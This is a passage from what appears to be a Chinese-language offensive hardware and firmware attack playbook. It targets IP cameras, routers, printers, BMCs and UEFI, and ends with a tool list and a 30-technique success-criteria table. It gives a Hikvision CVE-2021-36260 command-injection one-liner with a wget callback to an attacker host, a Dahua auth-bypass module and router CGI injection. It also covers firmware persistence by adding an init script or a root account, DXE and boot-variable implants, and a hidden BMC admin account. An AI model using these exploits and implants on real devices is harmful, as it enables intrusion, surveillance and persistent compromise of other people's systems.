python3 -c "from onvif import ONVIFCamera as C; c=C('10.0.0.5',80,'admin','admin'); print(c.devicemgmt.GetDeviceInformation()); print(c.media.GetProfiles()[0].token)"
hydra -L users.txt -P pass.txt -s 80 10.0.0.5 http-get /       # Web 面默认口令（https://github.com/vanhauser-thc/thc-hydra）
```
| 目标 | 漏洞 | 一把梭 |
| --- | --- | --- |
| Hikvision | CVE-2021-36260 命令注入 | `curl -sk -X PUT "http://10.0.0.5/SDK/webLanguage" --data '<?xml version="1.0"?><language>$(id>/tmp/p)</language>'` |
| Dahua | CVE-2021-33044/33045 认证绕过 | `msf> use exploit/linux/http/dahua_cctv_cve_2021_33044` |

**判据**：`ffprobe -rtsp_transport tcp "rtsp://<user>:<pass>@<ip>:554/..."` 输出 `Stream #0:0: Video: h264`；ONVIF 的 `GetDeviceInformation()` 返回 `Manufacturer` / `Model` 而非 `Unauthorized`；注入类 CVE 用 `$(wget -qO- http://<your-ip>/p)` 时监听端收到来自目标 IP 的 GET 请求。

### 6.2 路由器：固件提取 → 硬编码凭据 → 命令注入
```bash
binwalk -Me fw.bin && cd _fw.bin.extracted/squashfs-root
grep -rIn --binary-files=text -E '(admin|root):[^ ]{4,}|password=|passwd=' etc/ 2>/dev/null | head -30
strings -a -n 6 lib/libcmm.so lib/libnvram.so 2>/dev/null | egrep -i 'admin|passwd|secret|key' | head -30
ls -l etc/*.pem etc/*.crt 2>/dev/null                                    # 升级包签名密钥常见于此
find . -name '*.cgi' -o -name '*.asp' -o -name '*.lua' | head
grep -rIn --binary-files=text -E 'system\(|popen\(|doSystemCmd|execve?\(' usr/sbin usr/bin sbin lib 2>/dev/null | head -40
```
仿真验证（FirmAE 全自动，或手工跑单个 cgi 二分定位注入点）：
```bash
sudo ./run.sh -d /cases/fw.bin                                                     # FirmAE
sudo chroot . /usr/bin/qemu-mipsel-static -L /usr/lib -E REQUEST_METHOD=GET \
  -E QUERY_STRING='host=1.1.1.1;id' /usr/sbin/httpd                                # 手工：MIPS 小端 Web 服务
qemu-mipsel -L rootfs rootfs/usr/sbin/httpd -p 8080 & curl -s "http://127.0.0.1:8080/cgi-bin/diag.cgi?host=;id"
```
比改 Web 更隐蔽的固件层持久化：squashfs 里塞 `etc/init.d/S99upd`，或直接给 `/etc/passwd` 加 root，然后按 1.5 重打包刷回（校验绕过见 1.5）。

**判据**：`qemu-mipsel -L rootfs rootfs/usr/sbin/httpd -p 8080` 起得来且 `curl -s http://127.0.0.1:8080/` 返回 200/302（仿真可用）；注入验证看响应体里出现命令回显 `uid=0(root)`，盲注入看监听端收到 `wget` / `ping` 回连。

### 6.3 打印机：只给差异点
详细流程在 `voip-print-iot` 卡。硬件/固件侧差异：固件包多能官网直接下（免拆机档）、机内有 eMMC/NOR 可读、[PRET](https://github.com/RUB-NDS/PRET) 走 PJL/PostScript 面。
```bash
nmap -Pn -p 9100,631,515,161 10.0.0.6
printf '@PJL INFO ID\r\n' | nc -w 2 10.0.0.6 9100     # 9100 raw 是入口
pret.py 10.0.0.6 pjl
```

**判据**：`printf '@PJL INFO ID\r\n' | nc -w 2 10.0.0.6 9100` 返回 `@PJL INFO ID` 加具体型号字符串；PRET 连上后能执行 `@PJL INFO STATUS` 并回 `CODE=10001`。

---

## 七、物理访问的边界

### 7.1 三档分类：动手前先判定能到哪一档
| 档位 | 能力 | 典型手段 | 时间成本 | 可回滚 |
| --- | --- | --- | --- | --- |
| 纯软件可达 | 只有网络/账号 | 1.3 官网固件解包、6.x 设备漏洞、3.x IPMI 凭据命中 | 分钟级 | 完全 |
| 需拆机 | 能开机箱、接排针、上夹子 | 1.1 SPI 夹子、5.1 UART、5.2 U-Boot、2.6 内部刷写 | 1-3 小时 | 有全片 dump 即可 |
| 需焊接 | 要烙铁/热风/BGA | 拆焊 flash、eMMC 座子、5.3 JTAG 飞线、4.2 DMA 插卡 | 半天起 | 焊点痕迹不可回滚 |
判定顺序：能不能远程到 root → 有没有螺丝和 4 针排针 → 才轮到焊接。别为省 20 分钟把设备焊成砖。

### 7.2 拿到物理访问后的优先级排序
1. **读 flash（只读，不动写）**：`flashrom -r` 双份 + `sha256sum` 存档 —— 同时给你回滚能力和离线分析素材，永远第一。
2. **改启动（可逆，痕迹小）**：UART 进 U-Boot 改 `bootargs` 拿一次性 shell，或 `bcdedit`/`efibootmgr` 加启动项，掉电/删变量即恢复。
3. **植入固件（持久，不可回滚）**：DXE 插卷、squashfs 改包重刷、BMC 固件改包 —— 留哈希差异，只在"必须跨 OS 重装存活"时用。
配套纪律：动手前拍丝印/排针/跳线位，记录芯片丝印型号与电压（1.8V/3.3V），原厂包 + 全片 dump 一起存 `cases/<asset>/`，每次改完 `flashrom -v` 回读校验。

---

## 八、工具清单

| 名称 | GitHub | 用途 | 硬件依赖 |
| --- | --- | --- | --- |
| flashrom | https://github.com/flashrom/flashrom | SPI/并行 flash 读写校验擦除 | CH341A/FT2232H/板内 |
| binwalk | https://github.com/ReFirmLabs/binwalk | 固件签名扫描与递归解包 | 无 |
| unblob | https://github.com/onekey-sec/unblob | handler 链递归解包 + JSON 报告 | 无 |
| EMBA | https://github.com/e-m-b-a/emba | 固件自动化审计（静态+仿真） | 无 |
| FACT_core | https://github.com/fkie-cad/FACT_core | 固件分析平台 + Web 前端 + 版本对比 | 无 |
| firmware-mod-kit | https://github.com/rampageX/firmware-mod-kit | 解包 + 整包重打包 | 无 |
| sasquatch | https://github.com/devttys0/sasquatch | 厂商魔改 squashfs 解包 | 无 |
| squashfs-tools | https://github.com/plougher/squashfs-tools | 标准 squashfs 解/打包 | 无 |
| squashfs-tools-ng | https://github.com/AgentD/squashfs-tools-ng | lz4/zstd 新版压缩解包 | 无 |
| mtd-utils（镜像） | https://github.com/sigma-star/mtd-utils | mkfs.jffs2/ubinize/nanddump | 无 |
| jefferson | https://github.com/sviehb/jefferson | JFFS2 提取 | 无 |
| ubi_reader | https://github.com/jrspruitt/ubi_reader | UBI/UBIFS 卷提取 | 无 |
| dumpflash | https://github.com/ohjeongwook/dumpflash | NAND 裸片 dump + OOB 解析 | NAND 读卡器/座子 |
| FirmAE | https://github.com/pr0v3rbs/FirmAE | 全自动固件仿真 | 无 |
| firmadyne | https://github.com/firmadyne/firmadyne | 固件仿真 + 漏洞扫描 | 无 |
| firmware-analysis-toolkit | https://github.com/attify/firmware-analysis-toolkit | firmadyne 一键封装 | 无 |
| fwanalyzer | https://github.com/cruise-automation/fwanalyzer | 按规则做固件基线策略审计 | 无 |
| firmwalker | https://github.com/scriptingxss/firmwalker | 解包后快速搜敏感文件/凭据 | 无 |
| trommel | https://github.com/CERTCC/trommel | 解包目录的字符串/文件系统模糊搜 | 无 |
| IoTGoat | https://github.com/OWASP/IoTGoat | 故意不安全的 OpenWrt 固件（练手/复现） | MIPS 设备或仿真 |
| UEFITool | https://github.com/LongSoft/UEFITool | UEFI 卷/FFS/DXE 查看与替换 | 无 |
| uefi-firmware-parser | https://github.com/theopolis/uefi-firmware-parser | UEFI 结构解析（脚本化） | 无 |
| chipsec | https://github.com/chipsec/chipsec | 写保护/Secure Boot/SPI 描述符检测 | 目标机 root |
| me_cleaner | https://github.com/corna/me_cleaner | Intel ME 区域裁剪 | 编程器回刷 |
| edk2 | https://github.com/tianocore/edk2 | 编译 DXE 驱动/UEFI 应用 | 无 |
| efibootmgr | https://github.com/rhboot/efibootmgr | Linux 改 `Boot####` | 目标机 root |
| efivar | https://github.com/rhboot/efivar | NVRAM 变量读写 | 目标机 root |
| shim | https://github.com/rhboot/shim | 引导链签名/MOK（基线参照） | 无 |
| sbctl | https://github.com/Foxboron/sbctl | Secure Boot 密钥与自签引导器 | 目标机 root |
| tpm2-tools | https://github.com/tpm2-software/tpm2-tools | PCR 读取/事件日志解析 | TPM 2.0 |
| fwupd | https://github.com/fwupd/fwupd | 固件版本盘点与更新通道枚举 | 无 |
| ipmitool | https://github.com/ipmitool/ipmitool | IPMI 全功能（user/sol/sensor/chassis） | BMC 网络可达 |
| nmap | https://github.com/nmap/nmap | `ipmi-*`/`rtsp-*`/`pjl-*` NSE 脚本 | 无 |
| Metasploit | https://github.com/rapid7/metasploit-framework | ipmi_cipher_zero/ipmi_dumphashes/Dahua | 无 |
| pcileech | https://github.com/ufrisk/pcileech | PCIe/USB3380 DMA 内存读写 | FPGA 板或 USB3380-EVK |
| pcileech-fpga | https://github.com/ufrisk/pcileech-fpga | PCILeech 的 FPGA 固件 | FPGA 板 |
| MemProcFS | https://github.com/ufrisk/MemProcFS | 内存 dump 挂成文件系统 | 无 |
| pciutils | https://github.com/pciutils/pciutils | `lspci -vv` 看设备/固件版本 | 无 |
| ethtool | https://github.com/ethtool/ethtool | NIC 固件版本、EEPROM dump | 目标机 root |
| usbguard | https://github.com/USBGuard/usbguard | USB 设备白名单 | 目标机 root |
| facedancer | https://github.com/greatscottgadgets/facedancer | USB 设备侧仿真与 fuzz | GreatFET 等 |
| luna | https://github.com/greatscottgadgets/luna | USB 协议分析/注入 | LUNA 板 |
| lanturtle-modules | https://github.com/hak5/lanturtle-modules | 串接式网络跳板载荷 | LAN Turtle |
| jtagulator | https://github.com/grandideastudio/jtagulator | JTAG/UART 引脚自动定位 | JTAGulator 板 |
| JTAGenum | https://github.com/cyphunk/JTAGenum | Arduino 版 JTAG 引脚扫描 | Arduino |
| openocd | https://github.com/openocd-org/openocd | JTAG/SWD 调试与 flash dump | J-Link/FT2232/Black Magic |
| blackmagic | https://github.com/blackmagic-debug/blackmagic | 自带 GDB server 的探针固件 | Black Magic Probe |
| libsigrok | https://github.com/sigrokproject/libsigrok | 逻辑分析命令行解码（SPI/I2C/UART） | fx2lafw 等分析仪 |
| pulseview | https://github.com/sigrokproject/pulseview | 逻辑分析 GUI + 解码器叠加 | 同上 |
| picocom | https://github.com/npat-efault/picocom | 串口终端（最小依赖） | USB-TTL |
| minicom | https://github.com/Distrotech/minicom | 串口终端（老环境标配） | USB-TTL |
| tio | https://github.com/tio/tio | 串口终端（自动重连） | USB-TTL |
| cameradar | https://github.com/Ullaakut/cameradar | RTSP 路径爆破 + 默认口令 | 无 |
| python-onvif | https://github.com/quatanium/python-onvif | ONVIF 设备/媒体/PTZ 调用 | 无 |
| PRET | https://github.com/RUB-NDS/PRET | 打印机 PJL/PS 面利用 | 9100/631 可达 |
| routersploit | https://github.com/threat9/routersploit | 嵌入式设备/路由器漏洞利用 | 无 |
| hydra | https://github.com/vanhauser-thc/thc-hydra | 通用口令爆破 | 无 |
| esptool | https://github.com/espressif/esptool | ESP32/ESP8266 固件读写 | USB-TTL |
| avrdude | https://github.com/avrdudes/avrdude | AVR 固件读写（ISP/JTAG） | USBasp/Arduino ISP |
| picotool | https://github.com/raspberrypi/picotool | RP2040 BOOTSEL 固件读写 | USB |
| usbboot | https://github.com/raspberrypi/usbboot | BCM/RP2040 免拆机 boot 与 eMMC 访问 | USB |
| radare2 | https://github.com/radareorg/radare2 | 反汇编固件内 MIPS/ARM 二进制 | 无 |
| ghidra | https://github.com/NationalSecurityAgency/ghidra | 反编译找校验函数/注入点 | 无 |
| u-boot | https://github.com/u-boot/u-boot | 引导器源码（改 bootargs/校验逻辑参照） | 无 |
| openwrt | https://github.com/openwrt/openwrt | 社区固件源码（对比厂商改动） | 无 |
| qemu | https://github.com/qemu/qemu | 单二进制仿真（跑固件内 cgi/httpd） | 无 |

（`mmc-utils`、`ipmiutil` 上游在 kernel.org / SourceForge，无 GitHub 主库；本表其余 GitHub 地址均已 `curl -L -o /dev/null -w '%{http_code}'` 校验返回 200。）

---

## 判据速查表（全 30 手法）

按正文节号 1.1 → 7.2 顺序排，编号 1-30 与节号一一对应。每格都是可直接对照终端输出的一句话。

| 手法 | 前置（缺了做不成） | 成功判据 | 失败特征 |
| --- | --- | --- | --- |
| 1 · 1.1 SPI 外部提取（CH341A 夹子） | 夹子 8 脚全接触；芯片电压已判明（1.8V 必须换 1.8V 适配器）；目标板断电；flashrom 支持该芯片 ID | 探测行打印 `Found Winbond flash chip "W25Q128.V" (16384 kB, SPI)`；两遍 dump 的 `sha256sum` 一致、`cmp` 无输出、脚本打出 `READ_OK` | `No EEPROM/flash device found`；型号显示 `unknown`；dump 全 `FF`/全 `00`；两遍 sha256 不同、`cmp` 报 `differ: byte 0` |
| 2 · 1.2 eMMC / NAND 分区提取 | root 或 eMMC 转 SD 座子 / EasyJTAG；`mmc-utils` 可用；boot 区先 `mmc bootpart enable`；NAND 必须留 OOB | `mmc extcsd read` 打出 `PARTITION_CONFIG` 与 `BOOT_PARTITION_ENABLE`；boot0 / boot1 / user 三份落盘且 `sha256sum` 互不相同；`dd` 字节数 = `blockdev --getsize64` | `/dev/mmcblk0boot0` 不存在（boot 区没使能）；`dd` 报 `Input/output error`；dump 大小小于容量；`ubireader` 报 `bad magic`（OOB 丢了） |
| 3 · 1.3 固件包下载 + binwalk/unblob 解包 | 厂商升级包到手；binwalk 或 unblob 装好；unblob 外部依赖（7z / lz4 / jefferson）齐 | `binwalk -Me` 输出含 `Squashfs filesystem` / `JFFS2 filesystem` / `uImage header` 之一；`_*.extracted/` 下出 `squashfs-root`；unblob `report.json` 里 `unknown_chunks` 体积占比 < 10% | binwalk 只报 `0x0 ... firmware.bin` 一条（没识别任何签名）；extractions 目录空；`missing external dependency: 7z`；unknown 段占大头 |
| 4 · 1.4 文件系统挂载 / 改包 | unsquashfs 版本与镜像压缩算法匹配（或换 sasquatch / squashfs-tools-ng）；JFFS2 要 mtdram+mtdblock 或 jefferson | `unsquashfs -d rootfs` 退出 0 且 `ls rootfs/bin rootfs/etc/init.d` 有内容；`mount -t jffs2 /dev/mtdblock0 /mnt/jffs2` 返回 0；`ubireader_extract_files` 产出 `out/files/etc/` | `unsquashfs: failed to read superblock`（版本/压缩不符）；`Cannot mount`；jefferson 报 magic 错；`ls` 空目录；重打包漏 `-e` 导致设备挂不上 |
| 5 · 1.5 重打包 + 完整性校验绕过 | FMK 编译通过；mkfs.jffs2 / mksquashfs / ubinize 齐；原包页块参数已知；签名校验点在用户态 | `./build_firmware.sh` 退出 0 且 `newfw.bin` 与原包大小差 < 一个擦除块；`mkimage -l newfw.bin` 打印 `Image Name/Type/Data Size`；设备能起 | `mkimage -l` 报 `Bad Magic Number` 或 CRC 错；刷入后卡在 `Starting kernel`；`total_bytes` 不符导致 mount 失败；`signature invalid` |
| 6 · 2.1 UEFI 结构解析 | 有整片 dump（1.1 / 2.2 产出）；UEFITool 或 uefi-firmware-parser；知道目标 region | `UEFIExtract all` 产物展开到 `GUID` 目录且含 `PE32 section`；UEFITool 搜 `DXE driver` 命中 ≥1 条并列 File GUID | `Invalid FV header` / `Not a valid UEFI image`；只出一个 `Padding` 文件；region 大小与 `spi_desc` 声明不符；搜 `DXE driver` 零命中 |
| 7 · 2.2 chipsec 安全检查 | 目标机 root；chipsec 已装；内核模块可加载或 `/dev/mem` 可读 | `common.bios_wp` 打出各 region 写保护状态表；`common.secureboot.variables` 出 PK/KEK/db；`common.spi_desc` 出 5 个 region 读/写权限 | `Could not load the driver` / `Permission denied`；`Unable to map physical memory`；输出全 `Not supported`；`bios_wp` 只有 `N/A` |
| 8 · 2.3 DXE 驱动植入 | edk2 BaseTools 编译通过；目标 FV 卷级签名未生效（Boot Guard fuse 未烧）；BIOS 区可写 | `UEFIReplace` 输出 `Replaced`、退出码 0；重新 `UEFIExtract patched.bin` 后同 FV 内按 GUID 能搜到、体积 = `DrvHooks.ffs`；UEFI shell `drivers` 列出该驱动 | `UEFIReplace` 报 `not found` / `FV is signed`；`GenFfs` 报 `Invalid GUID`；POST 卡死；`Firmware Verification Failed` |
| 9 · 2.4 Boot#### 变量劫持 | 目标机 root；ESP 可写（`mountvol S: /S`）；Secure Boot 未校验自定义 path（或已关）；NVRAM 非只读 | `efibootmgr -v` 新条目在 `BootOrder` 首位、`path` 指向 payload.efi；断电重启后 `bcdedit /enum firmware` 仍列出；ESP 上文件在 | `Could not create variable: Input/output error`；`BootOrder` 写完被固件回滚；重启后条目消失；`Security Violation` |
| 10 · 2.5 持久化案例复刻（CosmicStrand / ESPecter / BlackLotus） | 对应落点可写（SPI 里的 CSMCORE / ESP 分区 / 可回滚的旧 bootmgfw）；Boot Guard 未启用；有全片 dump 可回滚 | `tpm2_pcrread sha256:4` 与同型号同固件基线不同；`bcdedit /enum firmware` 出现 path 不在 `\EFI\Microsoft\Boot\` 的项；`esp-now.csv` 多出 `.efi` 或哈希变更；OS 重装后植入体仍存活 | `bios_wp` = enabled 拒写；`Security Violation` 卡引导；esp diff 只有时间戳变化（没落地）；重装后痕迹消失 |
| 11 · 2.6 刷写（flashrom / AFU / FPT） | 已确认 `bios_wp` 与芯片电压；原厂完整镜像 + 全片 dump 在手；`--ifd` 路线需描述符放行 BIOS 区；供电稳定 | `flashrom` 打印 `Erasing and writing flash chip... VERIFIED`；回读 `flashrom -r` 后 sha256 与 patched.bin 一致；AFU 打印 `Firmware verify OK`；重启 POST 正常 | `Unprotecting flash region failed` / `BIOS region is write protected`；`Verification failed at 0x...`；`ROM ID mismatch`（AFU `/X` 未加）；刷完不亮机 |
| 12 · 2.7 UEFI 层检测 | 目标机 root；tpm2-tools；ESP 挂载权限；一份历史 `esp-baseline.csv` | `diff esp-baseline.csv esp-now.csv` 有输出（同名 .efi 哈希变或多出 .efi）；`tpm2_pcrread sha256:0,1,2,4,7` 与基线不符；`tpm2_eventlog` 出现非厂商签名的 EFI 映像度量 | `diff` 无输出且 PCR 与基线全等（该机无植入，非"检测成功"）；`TPM not found`；eventlog 为空；`mokutil --sb-state` 报 `EFI variables are not supported` |
| 13 · 3.1 BMC 默认凭据 | 623/UDP 与 443 可达；厂商默认口令表；ipmitool 与 curl | `mc info` 返回 `Manufacturer Name` 与 `Firmware Revision`；`fru print` 出序列号；`curl -sk -u admin:admin https://$BMC/redfish/v1/Managers/1` 返回 200 含 `FirmwareVersion` | `Unable to establish IPMI v2 / RMCP+ session`；`RAKP 2 message indicates an error : unauthorized name`；`Invalid user name`；Redfish 返回 401 |
| 14 · 3.2 BMC 加账号 | 已有 ADMINISTRATOR 会话；有空闲 user 槽（3-15）；channel 1 允许 `ipmi=on` | `user list` 第 3 槽显示 `svc-upd`；`user priv 3` 返回 `Privilege Level : ADMINISTRATOR`；新账号登录 `chassis status` 拿到 `Chassis Power is on` | `Insufficient privilege level`；槽位被占（该行已有名字）；`Privilege level is not valid`；新账号 `unauthorized name` |
| 15 · 3.3 SOL 串口跳板 | channel 1 已启用 sol payload；串口无其它会话占用；BMC 与 OS 控制台绑同一 UART | `sol activate` 刷出 BIOS/U-Boot/内核日志、回车出 `login:`；`sol info` 里 `Enabled : true`、`Active : true` | `SOL payload not enabled`；`SOL is currently busy`（已有会话）；连上全黑（波特率或 console 未绑）；`power cycle` 后日志断裂 |
| 16 · 3.4 BMC 固件漏洞（cipher 0 / RAKP / Redfish） | 623/UDP 可达；BMC 固件为未打补丁版本；RAKP 哈希离线爆破算力；nmap NSE 与 msf | `ipmi-cipher-zero` 输出 `VULNERABLE`；`ipmitool -C 0 -U anything` 返回 `Chassis Power is on`；`ipmi_dumphashes` 抓到 `RAKP-HASH` 行；匿名 Redfish 返回 200 + JSON | 脚本输出 `NOT VULNERABLE`；`authentication type unsupported`；哈希抓到但 hashcat 无解；Redfish 401 |
| 17 · 3.5 IPMI 批量扫描 | 目标网段可路由；623/UDP 未被 ACL 拦；已知带外网段 | `ipmi-scan.gnmap` 出现 `623/open/udp` 行；循环打印出 ≥1 条 `10.0.0.x IPMI`；`ipmiutil discover` 输出含 IP 与 IPMI 版本 | gnmap 全 `623/closed/udp`；循环零输出（`-N 1 -R 1` 静默超时，去掉重定向才见错）；`ipmiutil` 报 `no response` |
| 18 · 4.1 网卡固件改写 | 目标机 root；驱动支持 `ethtool -E/-f`；已知厂商 magic 与 EEPROM 布局；已做 `ethtool -e` 全量备份 | `ethtool -i eth0` 的 `firmware-version` 变成目标值；`ethtool -e` 回读 sha256 与备份不同；`dmesg` 出现固件加载成功行 | `Cannot set EEPROM data` / `Operation not permitted`；magic 错导致 `ethtool -e` 全 `ff`；网卡从 `lspci` 消失（变砖）；`firmware-version` 不变 |
| 19 · 4.2 PCIe / DMA（PCILeech） | FPGA 板（Screamer / LeetDMA）或 USB3380-EVK；目标机 IOMMU 未开或 thunderbolt `security=none`；VT-d 未启用 | `pcileech probe` 打印板卡/FPGA ID 与 PCIe 地址；`pcileech info` 列出物理内存范围；dump 产物前 4KiB 非全 `FF` 且 `strings` 捞到 `MZ`/`NTFS` | `No PCIe device found` / `Card not detected`；dump 全 `FF`（DMA 被 IOMMU 拦）；`kmdload` 被 DSE 拒；`security` 读数为 `secure` |
| 20 · 4.3 USB 设备侧（facedancer / luna） | GreatFET 或 LUNA 板；目标机 USB 未白名单；usbguard 未启用 | 目标机 `lsusb` 出现仿冒 VID/PID；`lsusb -v` 的 `iSerial`、`bcdDevice` 与真机一致；`udevadm info` 字段无差异 | `No GreatFET found`；目标机 `dmesg` 报 `device descriptor read/64, error -71`；`usbguard list-devices` 显示 `block`；枚举后立即掉线 |
| 21 · 4.4 键盘记录器 / 网口串接识别 | 能接触线缆与主机；lsusb、ethtool、tcpdump、arpwatch 可运行 | `lsusb` 显示同一设备既是 HID 键盘又有大容量存储接口；`ethtool eth0` 的 `Speed` 从 1000Mb/s 掉到 `100Mb/s`；`arp -an` 多出陌生 MAC、`tcpdump -e arp` 看到中间转发 | `Speed: 1000Mb/s` 且 ARP 表无新增 MAC（该段无内联件）；`dmesg` 只有正常 `hid-generic` 绑定；`lsusb` 无存储类接口 |
| 22 · 5.1 UART 定位 | 3.3V USB-TTL；万用表；4 针排针已定位；GND 先确认；板子可反复上下电 | `ls -l /dev/ttyUSB*` 有节点；匹配波特率后 `strings` 出可读引导日志、含 `U-Boot` / `login:`；敲回车有响应 | `/dev/ttyUSB*` 不存在（ch341/ftdi 未绑）；全乱码（波特率或电平错）；`Permission denied`（不在 dialout 组）；只有单向输出（RX 没接对） |
| 23 · 5.2 U-Boot 交互 | 已拿到 UART 控制台；`bootdelay` 有窗口或能短接 flash CS 制造启动失败；`bootargs` 未签名只读 | `printenv` 有输出（进到 `U-Boot>`）；改完 `cat /proc/cmdline` 显示注入参数、`id` 返回 `uid=0(root)`；`tftpput` 落地大小等于 `0x1000000` | 提示符一闪而过（`bootdelay` 为 0，需短接 CS）；`Environment is read-only`；`init=/bin/sh` 后 kernel panic；`TFTP error: 'Access violation'` |
| 24 · 5.3 JTAG / SWD | JTAGulator / JTAGenum 定位出 TCK/TMS/TDI/TDO；OpenOCD 有对应 target 配置；调试口未熔断（RDP / fuse 未锁） | telnet 4444 里 `scan_chain` / `flash banks` 返回 1 个 bank 及地址范围；`reset halt` 后 `reg pc` 有效、`mdw 0x0 4` 非全 `0xffffffff`；`dump_image` 产物能被 binwalk 识别 | `JTAG scan chain interrogation failed`；`flash banks` 返回 `0 banks`；`mdw` 全 `0xffffffff`（读保护或没 halt）；`Target not examined yet` |
| 25 · 5.4 逻辑分析抓时序 | fx2lafw / glasgow 分析仪；探针接 CS/CLK/MOSI/MISO（或 SDA/SCL）；采样率 ≥ 4× 总线频率；触发设在 CS 下降沿 | `-P spi:...` 解出 MOSI 首字节 `0x03` 或 `0x0B`、后 3 字节为递增地址；`-A spi=mosi-data` 有非空行；`-A i2c=data-read` 出寄存器值 | 解码零行（采样率不足或探针接错）；字节乱跳（没共地）；`.sr` 里 CS 无下降沿（触发没抓到）；全 `0xff`（MISO 悬空） |
| 26 · 6.1 摄像头 RTSP / ONVIF | 554/80/8000 可达；cameradar 路径字典；ONVIF 凭据或匿名 DESCRIBE 可用 | `cameradar` 输出带凭据的 `rtsp://user:pass@ip:554/...`；`ffprobe` 出 `Stream #0:0: Video: h264`；`GetDeviceInformation()` 返回 `Manufacturer` 与 `Model`；注入时监听端收到目标 IP 请求 | `401 Unauthorized` / `DESCRIBE failed`；所有路径 `404`；ONVIF 报 `Unauthorized`；注入后监听端零请求且读不到回显文件 |
| 27 · 6.2 路由器固件（凭据 + 注入） | 官方固件包可下；binwalk 能解出 squashfs；FirmAE 或 qemu 能起 httpd；CGI 里存在 `system` / `popen` 调用 | grep 出明文 `admin:xxx`；`qemu-mipsel` 起 httpd 且 `curl -s http://127.0.0.1:8080/` 非空；注入响应体含 `uid=0(root)` 或监听端收到回连 | binwalk 零签名；grep 无命中（凭据在 NVRAM 不在文件）；`Invalid ELF` / `No such file`（`-L` 库路径错）；注入无回显（异步执行，需写文件再读） |
| 28 · 6.3 打印机 PJL / PS | 9100 或 631 可达；设备未关 PJL；PRET 依赖 python3 与 pysnmp | `@PJL INFO ID` 返回型号字符串；`@PJL INFO STATUS` 回 `CODE=10001`；`pret.py ip pjl` 进交互并能 `ls` 出文件系统 | `9100/tcp closed`；只回 `@PJL ECHO` 或空；`Timeout`（只开 631 IPP）；`pret.py` 报 `Connection refused` |
| 29 · 7.1 物理档位判定 | 能远程执行命令（判纯软件档）；能拆机箱看到排针（判拆机档）；有烙铁热风（焊接档） | 远程 `id` 返回 `uid=0` = 纯软件档；板上测到 3.3V 常高且上电跳变的 4 针排针 = 拆机档；只有 BGA 焊盘无排针 = 焊接档；三档各自写出时间预算与回滚路径 | 把测试点当 UART（排针存在但无时序跳变）；远程非 root 就断言需拆机（漏了 1.3 官网固件路线）；判定后无回滚路径（无全片 dump） |
| 30 · 7.2 优先级与回滚纪律 | `cases/<asset>/` 已建；原厂完整镜像在手；双份 dump 的 sha256 已存档；回滚路径明确（双 BIOS / 编程器） | 每步后 `flashrom -v` 回读 `VERIFIED`；`cases/<asset>/` 内 dump_a / dump_b / original 三份 sha256 齐全；改完能回滚原镜像并正常启动 | 无 dump 直接写（不可回滚）；`Verification failed`；目录里只有一份 dump；回滚后不开机 |
